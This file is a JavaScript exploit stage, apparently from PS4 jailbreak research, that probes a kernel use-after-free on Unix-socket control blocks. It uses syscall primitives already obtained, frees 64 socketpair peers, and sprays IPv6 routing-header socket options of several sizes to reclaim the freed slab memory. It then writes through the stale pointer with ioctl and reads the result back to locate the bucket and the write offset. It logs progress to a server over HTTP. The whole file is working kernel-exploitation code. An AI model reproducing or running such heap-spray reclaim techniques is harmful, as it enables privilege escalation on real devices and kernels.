(function(){
  // AFX RECLAIM PROBE -- after close(peer), spray different bucket sizes
  // to reclaim the freed unpcb, then ioctl through the stale pointer and
  // read back the spray buffer to detect: (1) which bucket the unpcb is in,
  // (2) at what offset the ioctl writes.
  //
  // The spray uses IPv6 RTHDR setsockopt which can be read back with
  // getsockopt, and UDP u512-style setsockopt for smaller sizes.

  var r = { stage: "afx-reclaim-probe" };
  function CK(t, d) {
    try { var x = new XMLHttpRequest();
      x.open("POST", "t", true);
      x.setRequestHeader("Content-Type", "application/x-www-form-urlencoded");
      x.send("PS4-AFX-RECLAIM&tag=" + encodeURIComponent(t)
           + "&detail=" + encodeURIComponent(String(d)));
    } catch(e){}
  }
  var ef = libkernelBase.add32(off.k__error);
  function E(){ var qq = callAddr(ef); return p.read4(new int64(qq.lo, qq.hi))|0; }
  function h32(v){ return "0x" + (v >>> 0).toString(16); }

  // ---- PHASE 1: confirm structural UAF is live ----
  var fdsC = alloc(8);
  sc(135, 1, 1, 0, fdsC.addr);
  var cfd0 = fdsC.dv.getInt32(0, true), cfd1 = fdsC.dv.getInt32(4, true);
  var cv = alloc(8); cv.dv.setUint32(0, 1, true);
  var pre = sc(54, cfd0, 0x80049301, cv.addr).i32;
  sc(6, cfd1);
  cv.dv.setUint32(0, 1, true);
  var post = sc(54, cfd0, 0x80049301, cv.addr).i32;
  sc(6, cfd0);
  r.uaf_confirm = { before: pre, after: post, structural: post === 0 };
  CK("UAF", "before=" + pre + " after=" + post + " structural=" + (post === 0));
  if (post !== 0) {
    r.verdict = "UAF NOT STRUCTURAL -- ioctl fails after close, no reclaim possible";
    CK("VERDICT", r.verdict);
    return JSON.stringify(r, null, 2);
  }

  // ---- PHASE 2: mass free + spray to find the slab bucket ----
  // Strategy: create N socketpairs, close all peers (freeing N unpcbs),
  // then spray N objects of size S. If size S matches the unpcb bucket,
  // the spray reclaims the freed slots. We detect this by filling the
  // spray with a known MARKER byte and then calling ioctl on each fd0.
  // If the ioctl writes into our spray buffer, getsockopt reads back
  // the modification.

  var AF_INET6 = 28, SOCK_DGRAM = 2, IPPROTO_IPV6 = 41;
  var IPV6_RTHDR = 51, IPV6_PKTINFO = 46, IPV6_TCLASS = 61;

  // rthdr builder: type0, n segments -> 8 + 16*n bytes
  function buildRthdr(rec, n, marker) {
    rec.u8.fill(marker & 0xff);
    rec.dv.setUint8(0, 0);           // ip6r_nxt
    rec.dv.setUint8(1, n * 2);       // ip6r_len
    rec.dv.setUint8(2, 0);           // ip6r_type
    rec.dv.setUint8(3, n);           // ip6r_segleft
    return 8 + 16 * n;
  }

  // try different spray sizes to match the unpcb bucket
  var SPRAY_CONFIGS = [
    { name: "bucket-128", n: 7,  size: 120,  note: "7 segments = 120 bytes" },
    { name: "bucket-256", n: 15, size: 248,  note: "15 segments = 248 bytes" },
    { name: "bucket-512", n: 31, size: 504,  note: "31 segments = 504 bytes" },
  ];

  var NPAIRS = 64;    // number of socketpairs per trial
  var NSPRAY = 128;   // number of spray sockets per trial

  r.trials = [];

  for (var ci = 0; ci < SPRAY_CONFIGS.length; ci++) {
    var cfg = SPRAY_CONFIGS[ci];
    CK("TRIAL", cfg.name + " (" + cfg.size + " bytes, " + cfg.note + ")");

    // 1. create NPAIRS socketpairs
    var pairs = [], fd0s = [];
    for (var pi = 0; pi < NPAIRS; pi++) {
      var pf = alloc(8);
      if (sc(135, 1, 1, 0, pf.addr).i32 !== 0) break;
      var f0 = pf.dv.getInt32(0, true), f1 = pf.dv.getInt32(4, true);
      pairs.push({ fd0: f0, fd1: f1 });
      fd0s.push(f0);
    }
    CK("PAIRS", pairs.length + " socketpairs created");

    // 2. set the flag on each fd0 BEFORE closing peers (baseline)
    var setVal = alloc(8); setVal.dv.setUint32(0, 1, true);
    for (var si = 0; si < pairs.length; si++)
      sc(54, pairs[si].fd0, 0x80049301, setVal.addr);

    // 3. close ALL peers -- freeing NPAIRS unpcbs into the slab
    for (var di = 0; di < pairs.length; di++)
      sc(6, pairs[di].fd1);
    CK("FREED", pairs.length + " peers closed (unpcbs freed)");

    // 4. spray NSPRAY IPv6 sockets with rthdr of this size
    var spraySocks = [], sprayBuf = alloc(cfg.size + 16);
    var sprayLen = buildRthdr(sprayBuf, cfg.n, 0xCC);  // fill with 0xCC marker
    for (var spi = 0; spi < NSPRAY; spi++) {
      var sf = sc(97, AF_INET6, SOCK_DGRAM, 0).i32;  // socket
      if (sf < 0) break;
      // tag each spray buffer with its index at bytes 4-7
      sprayBuf.dv.setUint32(4, (0xCC000000 | spi) >>> 0, true);
      sc(105, sf, IPPROTO_IPV6, IPV6_RTHDR, sprayBuf.addr, sprayLen);
      spraySocks.push(sf);
    }
    CK("SPRAYED", spraySocks.length + " sockets, " + sprayLen + " bytes each");

    // 5. ioctl through the stale fd0s -- if the spray reclaimed a unpcb,
    //    the ioctl writes 4 bytes (our value) into the spray buffer
    var writeVal = alloc(8); writeVal.dv.setUint32(0, 0xDEAD0001, true);
    var ioctlOk = 0, ioctlFail = 0;
    for (var ii = 0; ii < fd0s.length; ii++) {
      var irc = sc(54, fd0s[ii], 0x80049301, writeVal.addr).i32;
      if (irc === 0) ioctlOk++; else ioctlFail++;
    }
    CK("IOCTL", "ok=" + ioctlOk + " fail=" + ioctlFail);

    // 6. read back all spray buffers and check for the 0xDEAD0001 marker
    var readBuf = alloc(cfg.size + 16);
    var readLen = alloc(4);
    var hits = [], modified = 0;
    for (var ri = 0; ri < spraySocks.length; ri++) {
      readLen.dv.setInt32(0, sprayLen, true);
      readBuf.u8.fill(0);
      var grc = sc(118, spraySocks[ri], IPPROTO_IPV6, IPV6_RTHDR,
                   readBuf.addr, readLen.addr).i32;  // getsockopt
      if (grc !== 0) continue;

      // scan for 0xDEAD0001 anywhere in the buffer
      for (var off2 = 0; off2 + 4 <= sprayLen; off2 += 4) {
        var w = readBuf.dv.getUint32(off2, true) >>> 0;
        if (w === 0xDEAD0001) {
          modified++;
          hits.push({ spray_idx: ri, offset: h32(off2), spray_fd: spraySocks[ri] });
          break;
        }
      }
    }
    CK("READBACK", "modified=" + modified + " hits=" + hits.length);

    // 7. also check: did ANY byte change from 0xCC in any spray buffer?
    var anyChange = 0;
    for (var ri2 = 0; ri2 < spraySocks.length && anyChange < 4; ri2++) {
      readLen.dv.setInt32(0, sprayLen, true);
      readBuf.u8.fill(0);
      var grc2 = sc(118, spraySocks[ri2], IPPROTO_IPV6, IPV6_RTHDR,
                    readBuf.addr, readLen.addr).i32;
      if (grc2 !== 0) continue;
      for (var off3 = 8; off3 < sprayLen; off3++) {
        if (readBuf.u8[off3] !== 0xCC && off3 !== 4 && off3 !== 5 && off3 !== 6 && off3 !== 7) {
          anyChange++;
          if (anyChange <= 3) {
            var dump = "";
            for (var dd = Math.max(0, off3 - 4); dd < Math.min(sprayLen, off3 + 12); dd++)
              dump += (readBuf.u8[dd] < 16 ? "0" : "") + readBuf.u8[dd].toString(16);
            hits.push({ spray_idx: ri2, changed_offset: h32(off3), hex: dump, type: "byte-change" });
          }
          break;
        }
      }
    }

    var trial = {
      config: cfg.name, spray_size: sprayLen, spray_count: spraySocks.length,
      pairs: pairs.length, ioctl_ok: ioctlOk, ioctl_fail: ioctlFail,
      marker_hits: modified, any_byte_change: anyChange,
      hits: hits.slice(0, 8)
    };
    r.trials.push(trial);
    CK("TRIAL-RESULT", cfg.name + " marker_hits=" + modified + " byte_changes=" + anyChange
      + " ioctl_ok=" + ioctlOk);

    // cleanup
    for (var ci2 = 0; ci2 < spraySocks.length; ci2++) sc(6, spraySocks[ci2]);
    for (var ci3 = 0; ci3 < fd0s.length; ci3++) sc(6, fd0s[ci3]);

    if (modified > 0) {
      r.verdict = "RECLAIM CONFIRMED at " + cfg.name + " (" + sprayLen + " bytes) -- "
        + modified + " spray buffers modified at offset(s) "
        + hits.filter(function(h){return h.offset;}).map(function(h){return h.offset;}).join(",");
      CK("VERDICT", r.verdict);
      return JSON.stringify(r, null, 2);
    }
  }

  r.verdict = "NO RECLAIM DETECTED at any tested bucket size. "
    + "The unpcb may be in a dedicated UMA zone (not general malloc).";
  CK("VERDICT", r.verdict);
  return JSON.stringify(r, null, 2);
})()
